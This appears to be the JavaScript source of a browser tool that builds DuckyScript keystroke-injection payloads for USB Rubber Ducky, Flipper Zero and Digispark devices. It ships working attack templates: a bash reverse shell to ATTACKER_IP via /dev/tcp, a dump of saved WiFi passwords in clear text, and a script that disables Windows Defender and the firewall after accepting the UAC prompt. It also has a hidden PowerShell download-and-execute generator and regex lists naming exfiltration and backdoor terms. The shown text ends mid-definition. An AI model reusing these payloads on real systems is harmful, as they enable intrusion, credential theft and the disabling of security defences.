window.tailwind = window.tailwind || {};
        tailwind.config = {
            theme: {
                extend: {
                    fontFamily: {
                        'display': ['JetBrains Mono', 'monospace'],
                        'mono': ['JetBrains Mono', 'monospace'],
                    },
                    colors: {
                        'duck': {
                            50: '#f5eaea',
                            100: '#f0cccc',
                            200: '#e89999',
                            300: '#e06666',
                            400: '#e00000',
                            500: '#b50000',
                            600: '#8d0000',
                        },
                        'cyber': {
                            900: '#0a0a0a',
                            800: '#111111',
                            700: '#181212',
                            600: '#211010',
                            500: '#351515',
                        }
                    },
                    animation: {
                        'glow': 'glow 2s ease-in-out infinite alternate',
                        'float': 'float 6s ease-in-out infinite',
                        'pulse-slow': 'pulse 4s cubic-bezier(0.4, 0, 0.6, 1) infinite',
                        'slide-up': 'slideUp 0.5s ease-out forwards',
                        'fade-in': 'fadeIn 0.3s ease-out forwards',
                    },
                    keyframes: {
                        glow: {
                            '0%': { boxShadow: '0 0 20px rgba(224, 0, 0, 0.3)' },
                            '100%': { boxShadow: '0 0 40px rgba(224, 0, 0, 0.6)' }
                        },
                        float: {
                            '0%, 100%': { transform: 'translateY(0px)' },
                            '50%': { transform: 'translateY(-10px)' }
                        },
                        slideUp: {
                            '0%': { opacity: '0', transform: 'translateY(20px)' },
                            '100%': { opacity: '1', transform: 'translateY(0)' }
                        },
                        fadeIn: {
                            '0%': { opacity: '0' },
                            '100%': { opacity: '1' }
                        }
                    }
                }
            }
        }

document.addEventListener('DOMContentLoaded', () => {
        // DOM Elements
        const $ = id => document.getElementById(id);
        const actionSelect = $('action-select');
        const actionOptionsContainer = $('action-options');
        const addActionBtn = $('add-action-btn');
        const scriptOutput = $('script-output');
        const lineNumbers = $('line-numbers');
        const copyBtn = $('copy-btn');
        const downloadBtn = $('download-btn');
        const clearBtn = $('clear-btn');
        const importBtn = $('import-btn');
        const fileInput = $('file-input');
        const toast = $('toast');
        const toastMessage = $('toast-message');
        const toastIcon = $('toast-icon');
        const actionQueueContainer = $('action-queue');
        const stepCount = $('step-count');
        const profileSelect = $('profile-select');
        const advancedEditBtn = $('advanced-edit-btn');
        const validationPanel = $('validation-panel');
        const validationList = $('validation-list');
        const validationSummary = $('validation-summary');
        const validationStatusDot = $('validation-status-dot');

        let actionQueue = [];
        let advancedEditMode = false;

        // Undo/Redo history
        const undoStack = [];
        const redoStack = [];
        const MAX_HISTORY = 50;
        const undoBtn = $('undo-btn');
        const redoBtn = $('redo-btn');

        const exportProfiles = {
            'rubber-ducky': { label: 'USB Rubber Ducky', platform: 'any', filename: 'payload.txt', extension: 'txt' },
            'flipper-zero': { label: 'Flipper Zero BadUSB', platform: 'any', filename: 'badusb.txt', extension: 'txt' },
            'digispark': { label: 'Digispark HID', platform: 'any', filename: 'payload.duck', extension: 'duck' },
            'generic': { label: 'Generic HID', platform: 'any', filename: 'payload.txt', extension: 'txt' },
            'markdown': { label: 'Markdown Docs', platform: 'any', filename: 'payload.md', extension: 'md' },
            'json-project': { label: 'Project JSON', platform: 'any', filename: 'ducky-project.json', extension: 'json' }
        };

        const riskLevels = {
            safe: { label: 'safe demo', icon: '🟢', className: 'bg-emerald-500/15 text-emerald-300' },
            caution: { label: 'system change', icon: '🟡', className: 'bg-yellow-500/15 text-yellow-300' },
            high: { label: 'lab only', icon: '🔴', className: 'bg-red-500/15 text-red-300' }
        };

        const highRiskPatterns = /(REVERSE|EXFIL|DUMP|DISABLE|BACKDOOR|PERSIST|DEFENDER|FIREWALL|SAM|KEYCHAIN|PASSWORD|WEBHOOK|FTP|HIDDEN_USER|SUDO)/i;
        const cautionRiskPatterns = /(EXEC|DOWNLOAD|CURL|WGET|ADMIN|WALLPAPER|SPEAK|FLIP|CHAOS|UPDATE|JITTER|EJECT|LOCK|SCREENSHOT|CRON)/i;
        const placeholderPatterns = ['ATTACKER_IP', 'YOUR_', 'REPLACE_', '<', 'example.com', 'webhook.site/xxx'];
        const knownCommands = new Set(['REM','STRING','STRINGLN','DELAY','DEFAULT_DELAY','DEFAULTDELAY','REPEAT','ATTACKMODE','LED','WAIT_FOR_BUTTON_PRESS','DEFINE','HOLD','RELEASE','GUI','WINDOWS','COMMAND','CONTROL','CTRL','ALT','SHIFT','ENTER','ESC','ESCAPE','SPACE','TAB','UPARROW','DOWNARROW','LEFTARROW','RIGHTARROW','HOME','END','PAGEUP','PAGEDOWN','DELETE','INSERT','CAPSLOCK','NUMLOCK','SCROLLLOCK','BACKSPACE','PRINTSCREEN','PAUSE','BREAK','APP','MENU','F1','F2','F3','F4','F5','F6','F7','F8','F9','F10','F11','F12']);

        function saveHistory() {
            undoStack.push(JSON.stringify(actionQueue));
            if (undoStack.length > MAX_HISTORY) undoStack.shift();
            redoStack.length = 0;
            updateUndoRedoButtons();
        }

        function undo() {
            if (undoStack.length === 0) return;
            redoStack.push(JSON.stringify(actionQueue));
            actionQueue = JSON.parse(undoStack.pop());
            renderAndGenerate();
            updateUndoRedoButtons();
            showToast('Undone', 'info');
        }

        function redo() {
            if (redoStack.length === 0) return;
            undoStack.push(JSON.stringify(actionQueue));
            actionQueue = JSON.parse(redoStack.pop());
            renderAndGenerate();
            updateUndoRedoButtons();
            showToast('Redone', 'info');
        }

        function updateUndoRedoButtons() {
            undoBtn.disabled = undoStack.length === 0;
            redoBtn.disabled = redoStack.length === 0;
        }

        function getRiskLevel(type, definition = getActionDefinition(type)) {
            if (highRiskPatterns.test(type) || highRiskPatterns.test(definition?.name || '') || highRiskPatterns.test(definition?.description || '')) return 'high';
            if (cautionRiskPatterns.test(type) || cautionRiskPatterns.test(definition?.name || '') || cautionRiskPatterns.test(definition?.description || '')) return 'caution';
            return 'safe';
        }

        function getTemplateRisk(template) {
            const levels = template.steps.map(step => getRiskLevel(step.type));
            if (levels.includes('high')) return 'high';
            if (levels.includes('caution')) return 'caution';
            return 'safe';
        }

        function riskBadge(level) {
            const risk = riskLevels[level] || riskLevels.safe;
            return `<span class="risk-badge ${risk.className}" title="Risk level: ${risk.label}">${risk.icon} ${risk.label}</span>`;
        }

        function platformBadge(platform) {
            if (!platform) return '';
            const className = platform === 'windows' ? 'bg-blue-500/20 text-blue-400' :
                platform === 'macos' ? 'bg-gray-500/20 text-gray-300' :
                platform === 'linux' ? 'bg-orange-500/20 text-orange-400' :
                'bg-purple-500/20 text-purple-400';
            return `<span class="platform-badge ${className}">${platform}</span>`;
        }

        function getProfile() {
            return exportProfiles[profileSelect.value] || exportProfiles['rubber-ducky'];
        }

        function formatExport(script) {
            const profile = getProfile();
            if (profile.extension === 'json') {
                return JSON.stringify({
                    name: 'Ducky project',
                    profile: profileSelect.value,
                    exportedAt: new Date().toISOString(),
                    steps: actionQueue,
                    script
                }, null, 2);
            }
            if (profile.extension === 'md') {
                const issues = validateScript(script);
                return `# Ducky Payload

- **Profile:** ${profile.label}
- **Steps:** ${actionQueue.length}
- **Validator:** ${issues.length ? `${issues.length} issue(s)` : 'No issues'}

\`\`\`duckyscript
${script}
\`\`\`
`;
            }
            if (profileSelect.value === 'flipper-zero') return script.replace(/^DEFAULTDELAY /gm, 'DEFAULT_DELAY ');
            return script;
        }

        function setAdvancedEditMode(enabled) {
            advancedEditMode = enabled;
            scriptOutput.readOnly = !enabled;
            advancedEditBtn.classList.toggle('bg-duck-500', enabled);
            advancedEditBtn.classList.toggle('text-cyber-900', enabled);
            advancedEditBtn.classList.toggle('bg-cyber-600', !enabled);
            advancedEditBtn.innerHTML = enabled
                ? '<svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M5 13l4 4L19 7"/></svg> Sync Builder'
                : '<svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M11 5H6a2 2 0 00-2 2v11a2 2 0 002 2h11a2 2 0 002-2v-5m-1.414-9.414a2 2 0 112.828 2.828L11.828 15H9v-2.828l8.586-8.586z"/></svg> Advanced Edit';
            if (enabled) scriptOutput.focus();
        }

        // Payload Templates
        const payloadTemplates = [
            {
                name: "Rickroll",
                description: "Opens the classic Rick Astley video in the browser",
                platform: "windows",
                steps: [
                    { type: 'ADD_COMMENT', value: 'Rickroll Payload' },
                    { type: 'ADD_DELAY', value: 1000 },
                    { type: 'PRESS_KEYS', value: 'GUI r' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'STRINGLN', value: 'https://www.youtube.com/watch?v=dQw4w9WgXcQ' },
                ]
            },
            {
                name: "Quick Info Grab (Windows)",
                description: "Dumps hostname, IP, and username to desktop file",
                platform: "windows",
                steps: [
                    { type: 'ADD_COMMENT', value: 'Quick Info Grab' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'PRESS_KEYS', value: 'GUI r' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'TYPE_TEXT', value: 'powershell' },
                    { type: 'PRESS_KEYS', value: 'ENTER' },
                    { type: 'ADD_DELAY', value: 1000 },
                    { type: 'STRINGLN', value: '"Hostname: $env:COMPUTERNAME`nUser: $env:USERNAME`nIP: $((Get-NetIPAddress -AddressFamily IPv4).IPAddress -join \', \')" | Out-File "$env:USERPROFILE\\Desktop\\info.txt"' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'STRINGLN', value: 'exit' },
                ]
            },
            {
                name: "Reverse Shell (Linux)",
                description: "Opens terminal and starts a bash reverse shell",
                platform: "linux",
                steps: [
                    { type: 'ADD_COMMENT', value: 'Linux Reverse Shell' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'PRESS_KEYS', value: 'CONTROL ALT t' },
                    { type: 'ADD_DELAY', value: 1000 },
                    { type: 'STRINGLN', value: 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' },
                ]
            },
            {
                name: "WiFi Password Exfil (Windows)",
                description: "Extracts saved WiFi passwords and saves to desktop",
                platform: "windows",
                steps: [
                    { type: 'ADD_COMMENT', value: 'WiFi Password Extraction' },
                    { type: 'PRESS_KEYS', value: 'GUI r' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'TYPE_TEXT', value: 'powershell' },
                    { type: 'PRESS_KEYS', value: 'ENTER' },
                    { type: 'ADD_DELAY', value: 1000 },
                    { type: 'STRINGLN', value: '(netsh wlan show profiles) | Select-String "All User Profile" | ForEach-Object { $_ -replace ".*: ", "" } | ForEach-Object { netsh wlan show profile name="$_" key=clear } | Out-File "$env:USERPROFILE\\Desktop\\wifi.txt"' },
                    { type: 'ADD_DELAY', value: 2000 },
                    { type: 'STRINGLN', value: 'exit' },
                ]
            },
            {
                name: "Wallpaper Prank (Windows)",
                description: "Changes wallpaper and speaks a message via TTS",
                platform: "windows",
                steps: [
                    { type: 'ADD_COMMENT', value: 'Wallpaper + TTS Prank' },
                    { type: 'PRESS_KEYS', value: 'GUI r' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'TYPE_TEXT', value: 'powershell' },
                    { type: 'PRESS_KEYS', value: 'ENTER' },
                    { type: 'ADD_DELAY', value: 1000 },
                    { type: 'STRINGLN', value: 'Add-Type -AssemblyName System.Speech; (New-Object System.Speech.Synthesis.SpeechSynthesizer).Speak("You have been hacked. Just kidding.")' },
                ]
            },
            {
                name: "macOS Terminal Recon",
                description: "Opens Terminal via Spotlight and runs basic recon",
                platform: "macos",
                steps: [
                    { type: 'ADD_COMMENT', value: 'macOS Recon' },
                    { type: 'PRESS_KEYS', value: 'GUI SPACE' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'TYPE_TEXT', value: 'Terminal' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'PRESS_KEYS', value: 'ENTER' },
                    { type: 'ADD_DELAY', value: 1000 },
                    { type: 'STRINGLN', value: 'echo "=== RECON ===" > ~/Desktop/recon.txt && hostname >> ~/Desktop/recon.txt && whoami >> ~/Desktop/recon.txt && ifconfig >> ~/Desktop/recon.txt && sw_vers >> ~/Desktop/recon.txt' },
                ]
            },
            {
                name: "Disable Defenses (Windows Admin)",
                description: "Disables Windows Defender and Firewall (requires admin)",
                platform: "windows",
                steps: [
                    { type: 'ADD_COMMENT', value: 'Disable Windows Defenses - Requires Admin' },
                    { type: 'PRESS_KEYS', value: 'GUI r' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'TYPE_TEXT', value: 'powershell' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'PRESS_KEYS', value: 'CONTROL SHIFT ENTER' },
                    { type: 'ADD_DELAY', value: 1500 },
                    { type: 'PRESS_KEYS', value: 'ALT y' },
                    { type: 'ADD_DELAY', value: 750 },
                    { type: 'STRINGLN', value: 'Set-MpPreference -DisableRealtimeMonitoring $true' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'STRINGLN', value: 'netsh advfirewall set allprofiles state off' },
                ]
            },
            {
                name: "DuckyScript 3.0 Demo",
                description: "Demonstrates ATTACKMODE, LED, and WAIT_FOR_BUTTON_PRESS",
                platform: "any",
                steps: [
                    { type: 'ADD_COMMENT', value: 'DuckyScript 3.0 Feature Demo' },
                    { type: 'ATTACKMODE', value: 'HID STORAGE' },
                    { type: 'LED_CONTROL', value: 'Y' },
                    { type: 'WAIT_FOR_BUTTON' },
                    { type: 'LED_CONTROL', value: 'G' },
                    { type: 'ADD_DELAY', value: 500 },
                    { type: 'STRINGLN', value: 'echo DuckyScript 3.0 is running!' },
                    { type: 'LED_CONTROL', value: 'OFF' },
                ]
            }
        ];

        // Save/Load LocalStorage
        const STORAGE_KEY = 'ducky_saved_scripts';

        function getSavedScripts() {
            try { return JSON.parse(localStorage.getItem(STORAGE_KEY)) || {}; } catch { return {}; }
        }

        function saveScript(name) {
            if (!name) return;
            const saves = getSavedScripts();
            saves[name] = { queue: actionQueue, date: new Date().toISOString() };
            localStorage.setItem(STORAGE_KEY, JSON.stringify(saves));
        }

        function loadScript(name) {
            const saves = getSavedScripts();
            if (saves[name]) {
                saveHistory();
                actionQueue = saves[name].queue;
                renderAndGenerate();
                showToast(`Loaded "${name}"`, 'success');
            }
        }

        function deleteScript(name) {
            const saves = getSavedScripts();
            delete saves[name];
            localStorage.setItem(STORAGE_KEY, JSON.stringify(saves));
        }

        // Key definitions grouped by category
        const keyMap = {
            "Special": ["ENTER", "ESC", "ESCAPE", "SPACE", "TAB"],
            "Navigation": ["UPARROW", "DOWNARROW", "LEFTARROW", "RIGHTARROW", "HOME", "END", "PAGEUP", "PAGEDOWN"],
            "Editing": ["DELETE", "INSERT", "CAPSLOCK", "NUMLOCK", "SCROLLLOCK", "BACKSPACE"],
            "System": ["PRINTSCREEN", "PAUSE", "BREAK", "APP", "MENU"],
            "Function": ["F1", "F2", "F3", "F4", "F5", "F6", "F7", "F8", "F9", "F10", "F11", "F12"]
        };

        // Action definitions with rich metadata
        const actionDefinitions = {
            "Core Functions": {
                TYPE_TEXT: {
                    name: "Type Text",
                    icon: "⌨️",
                    description: "Types the provided text as keystrokes",
                    inputs: () => `
                        <label for="string-input" class="block text-sm font-medium text-gray-400 mb-2">Text to type</label>
                        <textarea id="string-input" rows="3" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm resize-none" placeholder="Hello, world!"></textarea>
                    `,
                    builder: () => ({ value: $('string-input').value }),
                    generator: (a) => a.value ? [`STRING ${a.value}`] : null,
                    display: (a) => `<span class="text-gray-400">Type:</span> <span class="font-mono text-duck-300">"${a.value.length > 30 ? a.value.slice(0,30) + '...' : a.value}"</span>`
                },
                PRESS_KEYS: {
                    name: "Press Key(s)",
                    icon: "🎹",
                    description: "Press a key combination (with optional modifiers)",
                    inputs: () => {
                        const keyOptions = Object.entries(keyMap).map(([group, keys]) => 
                            `<optgroup label="${group}">${keys.map(k => `<option value="${k}">${k}</option>`).join('')}</optgroup>`
                        ).join('');
                        return `
                            <div class="mb-4">
                                <label class="block text-sm font-medium text-gray-400 mb-3">Modifier Keys</label>
                                <div class="flex flex-wrap gap-4">
                                    <label class="flex items-center gap-2 cursor-pointer group">
                                        <input type="checkbox" id="mod-ctrl" value="CONTROL" class="custom-checkbox">
                                        <span class="text-sm text-gray-300 group-hover:text-white transition-colors">Ctrl</span>
                                    </label>
                                    <label class="flex items-center gap-2 cursor-pointer group">
                                        <input type="checkbox" id="mod-alt" value="ALT" class="custom-checkbox">
                                        <span class="text-sm text-gray-300 group-hover:text-white transition-colors">Alt</span>
                                    </label>
                                    <label class="flex items-center gap-2 cursor-pointer group">
                                        <input type="checkbox" id="mod-shift" value="SHIFT" class="custom-checkbox">
                                        <span class="text-sm text-gray-300 group-hover:text-white transition-colors">Shift</span>
                                    </label>
                                    <label class="flex items-center gap-2 cursor-pointer group">
                                        <input type="checkbox" id="mod-gui" value="GUI" class="custom-checkbox">
                                        <span class="text-sm text-gray-300 group-hover:text-white transition-colors">Win/Cmd</span>
                                    </label>
                                </div>
                            </div>
                            <div>
                                <label for="main-key-select" class="block text-sm font-medium text-gray-400 mb-2">Primary Key</label>
                                <select id="main-key-select" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm">
                                    <option value="">(None)</option>
                                    <option value="CUSTOM">(Custom character...)</option>
                                    ${keyOptions}
                                </select>
                                <input type="text" id="custom-key-input" class="hidden input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mt-2" placeholder="e.g., r" maxlength="1">
                            </div>
                        `;
                    },
                    builder: () => {
                        const parts = [];
                        ['mod-ctrl', 'mod-alt', 'mod-shift', 'mod-gui'].forEach(id => {
                            if ($(id).checked) parts.push($(id).value);
                        });
                        const mainKeySelect = $('main-key-select');
                        let primaryKey = mainKeySelect.value;
                        if (primaryKey === 'CUSTOM') primaryKey = $('custom-key-input').value.trim();
                        if (primaryKey) parts.push(primaryKey.toUpperCase());
                        return { value: parts.join(' ') };
                    },
                    generator: (a) => a.value ? [a.value] : null,
                    display: (a) => `<span class="text-gray-400">Press:</span> <span class="font-mono text-emerald-400">${a.value}</span>`
                },
                STRINGLN: {
                    name: "Type Text + Enter",
                    icon: "↵",
                    description: "Types text and presses Enter at the end",
                    inputs: () => `
                        <label for="stringln-input" class="block text-sm font-medium text-gray-400 mb-2">Text to type (Enter at end)</label>
                        <input type="text" id="stringln-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="echo Hello">
                    `,
                    builder: () => ({ value: $('stringln-input').value }),
                    generator: (a) => a.value ? [`STRINGLN ${a.value}`] : null,
                    display: (a) => `<span class="text-gray-400">Type+Enter:</span> <span class="font-mono text-duck-300">"${a.value}"</span>`
                },
                ADD_DELAY: {
                    name: "Add Delay",
                    icon: "⏱️",
                    description: "Pauses script execution for specified milliseconds",
                    inputs: () => `
                        <label for="delay-input" class="block text-sm font-medium text-gray-400 mb-2">Delay (milliseconds)</label>
                        <input type="number" id="delay-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="1000" min="0" step="100">
                        <p class="text-xs text-gray-500 mt-2">1000ms = 1 second</p>
                    `,
                    builder: () => ({ value: $('delay-input').value || 1000 }),
                    generator: (a) => [`DELAY ${a.value}`],
                    display: (a) => `<span class="text-gray-400">Delay:</span> <span class="font-mono text-blue-400">${a.value}ms</span>`
                },
                ADD_COMMENT: {
                    name: "Add Comment",
                    icon: "💬",
                    description: "Adds a non-executing comment line for documentation",
                    inputs: () => `
                        <label for="rem-input" class="block text-sm font-medium text-gray-400 mb-2">Comment text</label>
                        <input type="text" id="rem-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white text-sm" placeholder="This section opens the terminal...">
                    `,
                    builder: () => ({ value: $('rem-input').value || '' }),
                    generator: (a) => [`REM ${a.value}`],
                    display: (a) => `<span class="text-gray-500 italic">// ${a.value}</span>`
                },
                DEFAULT_DELAY: {
                    name: "Set Default Delay",
                    icon: "⚙️",
                    description: "Sets automatic delay after EVERY command (only one allowed)",
                    inputs: () => `
                        <label for="default-delay-input" class="block text-sm font-medium text-gray-400 mb-2">Default delay after each command (ms)</label>
                        <input type="number" id="default-delay-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="100" min="0" step="50">
                    `,
                    builder: () => ({ value: $('default-delay-input').value || 100 }),
                    generator: (a) => [`DEFAULTDELAY ${a.value}`],
                    display: (a) => `<span class="text-gray-400">Default Delay:</span> <span class="font-mono text-purple-400">${a.value}ms</span>`
                },
                REPEAT: {
                    name: "Repeat Previous",
                    icon: "🔁",
                    description: "Repeats the last command multiple times",
                    inputs: () => `
                        <label for="repeat-input" class="block text-sm font-medium text-gray-400 mb-2">Number of repetitions</label>
                        <input type="number" id="repeat-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" value="1" min="1">
                    `,
                    builder: () => ({ value: $('repeat-input').value || 1 }),
                    generator: (a) => [`REPEAT ${a.value}`],
                    display: (a) => `<span class="text-gray-400">Repeat:</span> <span class="font-mono text-pink-400">×${a.value}</span>`
                },
                ATTACKMODE: {
                    name: "Attack Mode",
                    icon: "🎯",
                    description: "Sets the USB attack mode (DuckyScript 3.0)",
                    inputs: () => `
                        <label class="block text-sm font-medium text-gray-400 mb-3">USB Mode(s)</label>
                        <div class="flex flex-wrap gap-4">
                            <label class="flex items-center gap-2 cursor-pointer group">
                                <input type="checkbox" id="mode-hid" value="HID" class="custom-checkbox" checked>
                                <span class="text-sm text-gray-300 group-hover:text-white transition-colors">HID (Keyboard)</span>
                            </label>
                            <label class="flex items-center gap-2 cursor-pointer group">
                                <input type="checkbox" id="mode-storage" value="STORAGE" class="custom-checkbox">
                                <span class="text-sm text-gray-300 group-hover:text-white transition-colors">Storage</span>
                            </label>
                            <label class="flex items-center gap-2 cursor-pointer group">
                                <input type="checkbox" id="mode-off" value="OFF" class="custom-checkbox">
                                <span class="text-sm text-gray-300 group-hover:text-white transition-colors">Off</span>
                            </label>
                        </div>
                        <p class="text-xs text-gray-500 mt-3">Combine HID + STORAGE for composite device mode</p>
                    `,
                    builder: () => {
                        const modes = [];
                        ['mode-hid', 'mode-storage', 'mode-off'].forEach(id => {
                            if ($(id).checked) modes.push($(id).value);
                        });
                        return { value: modes.join(' ') || 'HID' };
                    },
                    generator: (a) => [`ATTACKMODE ${a.value}`],
                    display: (a) => `<span class="text-gray-400">Attack Mode:</span> <span class="font-mono text-red-400">${a.value}</span>`
                },
                LED_CONTROL: {
                    name: "LED Control",
                    icon: "💡",
                    description: "Controls the onboard LED color/state (DuckyScript 3.0)",
                    inputs: () => `
                        <label for="led-color" class="block text-sm font-medium text-gray-400 mb-2">LED Color</label>
                        <select id="led-color" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm">
                            <option value="R">Red</option>
                            <option value="G">Green</option>
                            <option value="B">Blue</option>
                            <option value="Y">Yellow</option>
                            <option value="C">Cyan</option>
                            <option value="M">Magenta</option>
                            <option value="W">White</option>
                            <option value="OFF">Off</option>
                        </select>
                    `,
                    builder: () => ({ value: $('led-color').value }),
                    generator: (a) => [`LED ${a.value}`],
                    display: (a) => {
                        const colors = {R:'text-red-400',G:'text-green-400',B:'text-blue-400',Y:'text-yellow-400',C:'text-cyan-400',M:'text-pink-400',W:'text-white',OFF:'text-gray-500'};
                        const names = {R:'Red',G:'Green',B:'Blue',Y:'Yellow',C:'Cyan',M:'Magenta',W:'White',OFF:'Off'};
                        return `<span class="text-gray-400">LED:</span> <span class="font-mono ${colors[a.value] || 'text-white'}">${names[a.value] || a.value}</span>`;
                    }
                },
                WAIT_FOR_BUTTON: {
                    name: "Wait for Button Press",
                    icon: "⏸️",
                    description: "Pauses script until the device button is pressed (DuckyScript 3.0)",
                    inputs: () => `<p class="text-sm text-gray-400">Script will pause and wait for the physical button on the device to be pressed before continuing.</p>`,
                    builder: () => ({}),
                    generator: () => [`WAIT_FOR_BUTTON_PRESS`],
                    display: () => `<span class="text-gray-400">Wait:</span> <span class="text-amber-400">Button Press</span>`
                },
                HOLD_RELEASE: {
                    name: "Hold Key(s)",
                    icon: "✊",
                    description: "Holds keys down, runs commands, then releases (DuckyScript 3.0)",
                    inputs: () => {
                        const keyOptions = Object.entries(keyMap).map(([group, keys]) =>
                            `<optgroup label="${group}">${keys.map(k => `<option value="${k}">${k}</option>`).join('')}</optgroup>`
                        ).join('');
                        return `
                            <label for="hold-key" class="block text-sm font-medium text-gray-400 mb-2">Key to hold</label>
                            <select id="hold-key" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3">
                                <option value="GUI">GUI (Win/Cmd)</option>
                                <option value="CONTROL">CONTROL</option>
                                <option value="ALT">ALT</option>
                                <option value="SHIFT">SHIFT</option>
                                ${keyOptions}
                            </select>
                            <label for="hold-cmd" class="block text-sm font-medium text-gray-400 mb-2">Command while held (one per line)</label>
                            <textarea id="hold-cmd" rows="3" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm resize-none" placeholder="STRING r"></textarea>
                        `;
                    },
                    builder: () => ({ key: $('hold-key').value, cmd: $('hold-cmd').value }),
                    generator: (a) => {
                        if (!a.key) return null;
                        const lines = [`HOLD ${a.key}`];
                        if (a.cmd) a.cmd.split('\n').filter(l => l.trim()).forEach(l => lines.push(`    ${l.trim()}`));
                        lines.push(`RELEASE ${a.key}`);
                        return lines;
                    },
                    display: (a) => `<span class="text-gray-400">Hold:</span> <span class="font-mono text-amber-400">${a.key}</span>`
                },
                DEFINE_VAR: {
                    name: "Define Variable",
                    icon: "📦",
                    description: "Defines a variable for use in the script (DuckyScript 3.0)",
                    inputs: () => `
                        <label for="var-name" class="block text-sm font-medium text-gray-400 mb-2">Variable name</label>
                        <input type="text" id="var-name" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="$MY_VAR">
                        <label for="var-value" class="block text-sm font-medium text-gray-400 mb-2">Value</label>
                        <input type="text" id="var-value" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="Hello World">
                    `,
                    builder: () => ({ name: $('var-name').value, val: $('var-value').value }),
                    generator: (a) => {
                        if (!a.name) return null;
                        return [`DEFINE ${a.name} = ${a.val || ''}`];
                    },
                    display: (a) => `<span class="text-gray-400">Define:</span> <span class="font-mono text-teal-400">${a.name || '?'} = ${(a.val || '').slice(0,20)}</span>`
                }
            },
            "Windows": {
                OPEN_RUN: {
                    name: "Open Run Dialog",
                    icon: "🪟",
                    description: "Opens the Windows Run dialog (Win + R)",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens the Windows Run dialog using <span class="font-mono text-duck-400">GUI r</span></p>`,
                    builder: () => ({}),
                    generator: () => [`GUI r`, `DELAY 500`],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-blue-400">Open Run Dialog</span>`
                },
                OPEN_CMD_ADMIN: {
                    name: "Open CMD (Admin)",
                    icon: "🖥️",
                    description: "Opens an elevated Command Prompt with UAC bypass",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens Command Prompt as Administrator, handles UAC prompt automatically</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open CMD as Admin', 'GUI r', 'DELAY 500', 'STRING cmd', 'DELAY 500', 'CONTROL SHIFT ENTER', 'DELAY 1500', 'ALT y', 'DELAY 750'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-red-400">CMD (Admin)</span>`
                },
                OPEN_PS_ADMIN: {
                    name: "Open PowerShell (Admin)",
                    icon: "⚡",
                    description: "Opens an elevated PowerShell window",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens PowerShell as Administrator, handles UAC prompt automatically</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open PS as Admin', 'GUI r', 'DELAY 500', 'STRING powershell', 'DELAY 500', 'CONTROL SHIFT ENTER', 'DELAY 1500', 'ALT y', 'DELAY 750'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-blue-400">PowerShell (Admin)</span>`
                },
                OPEN_TERMINAL: {
                    name: "Open Windows Terminal",
                    icon: "📟",
                    description: "Opens Windows Terminal app",
                    platform: "windows",
                    inputs: () => `<p class="text-sm text-gray-400">Opens Windows Terminal using the Run dialog</p>`,
                    builder: () => ({}),
                    generator: () => ['REM Open Windows Terminal', 'GUI r', 'DELAY 500', 'STRING wt', 'ENTER', 'DELAY 1000'],
                    display: () => `<span class="text-gray-400">Windows:</span> <span class="text-cyan-400">Terminal</span>`
                },
                DOWNLOAD_EXECUTE: {
                    name: "Download & Execute",
                    icon: "📥",
                    description: "Downloads and executes a file using PowerShell",
                    platform: "windows",
                    inputs: () => `
                        <label for="url-input" class="block text-sm font-medium text-gray-400 mb-2">Download URL</label>
                        <input type="text" id="url-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm mb-3" placeholder="http://example.com/file.exe">
                        <label for="output-input" class="block text-sm font-medium text-gray-400 mb-2">Output filename</label>
                        <input type="text" id="output-input" class="input-cyber w-full rounded-lg px-4 py-3 text-white font-mono text-sm" placeholder="payload.exe">
                    `,
                    builder: () => ({ url: $('url-input').value, output: $('output-input').value }),
                    generator: (a) => {
                        if (!a.url || !a.output) return null;
                        const cmd = `powershell -w hidden -c "IEX(New-Object Net.WebClient).DownloadFile('${a.url}','%TEMP%\\\\${a.output}');Start-Process '%TEMP%\\\\${a.output}'"`;
                        return [`REM Download & Execute`, `GUI r`, `DELAY 500`, `STRING ${cmd}`, `DELAY 500`, `ENTER`];
                    },
                    display: (a) => `<span class="text-gray-400">Download:</span> <span class="font-mono text-orange-400">${a.output || '?'}</span>`
                },
                DISABLE_DEFENDER: {
                    name: "Disable Windows Defender",
                    icon: "🛡️",
                    description: "Attempts to disable Windows Defender (requires admin)",
                    platform: "windows",
